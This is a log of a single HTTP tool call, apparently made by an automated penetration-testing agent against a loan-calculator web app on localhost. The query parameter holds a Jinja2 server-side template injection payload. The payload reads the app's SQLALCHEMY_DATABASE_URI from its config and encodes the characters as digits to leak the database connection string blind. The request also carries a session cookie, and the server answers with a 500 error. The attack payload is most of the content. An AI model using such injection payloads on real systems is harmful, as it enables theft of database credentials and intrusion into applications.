# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-21
- **Identifier**: unknown_chars_lowercase_test
- **Call ID**: 3JDbV4zuoSbk3HR3vLuqly2LHmG

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
keyword: loan_principal
method: GET
query-params: principal={%set u='%c'%95%}{%set val='%(' ~ 'SQLALCHEMY' ~ u ~ 'DATABASE' ~ u ~ 'URI)s' % config%}{%for c in val%}{%if c in 'sABCDEHILMQRSTUY%'%}{%else%}{%if c in 'abcdefghikjlmnopqrstuvwxyz'%}{%print(1)%}{%elif c in '@=;+&#!?'%}{%print(2)%}{%else%}{%print(9)%}{%endif%}{%endif%}{%endfor%}{%print(7*7)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (790 bytes):
GET /total_loan_payments?principal=%7B%25set+u%3D%27%25c%27%2595%25%7D%7B%25set+val%3D%27%25%28%27+~+%27SQLALCHEMY%27+~+u+~+%27DATABASE%27+~+u+~+%27URI%29s%27+%25+config%25%7D%7B%25for+c+in+val%25%7D%7B%25if+c+in+%27sABCDEHILMQRSTUY%25%27%25%7D%7B%25else%25%7D%7B%25if+c+in+%27abcdefghikjlmnopqrstuvwxyz%27%25%7D%7B%25print%281%29%25%7D%7B%25elif+c+in+%27%40%3D%3B%2B&%23%21%3F%27%25%7D%7B%25print%282%29%25%7D%7B%25else%25%7D%7B%25print%289%29%25%7D%7B%25endif%25%7D%7B%25endif%25%7D%7B%25endfor%25%7D%7B%25print%287%2A7%29%25%7D=&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 228ns, connect: 198.148µs, server: 4.281809ms, total: 4.926187ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] response packet [size:530] saved to /home/djx/yakit-projects/temp/http-response-2772346414.txt
[info] response packet (530 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Fri, 04 Dec 2026 07:36:47 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

[info] searching keyword pattern: loan_principal
``````````

## STDERR

(empty)
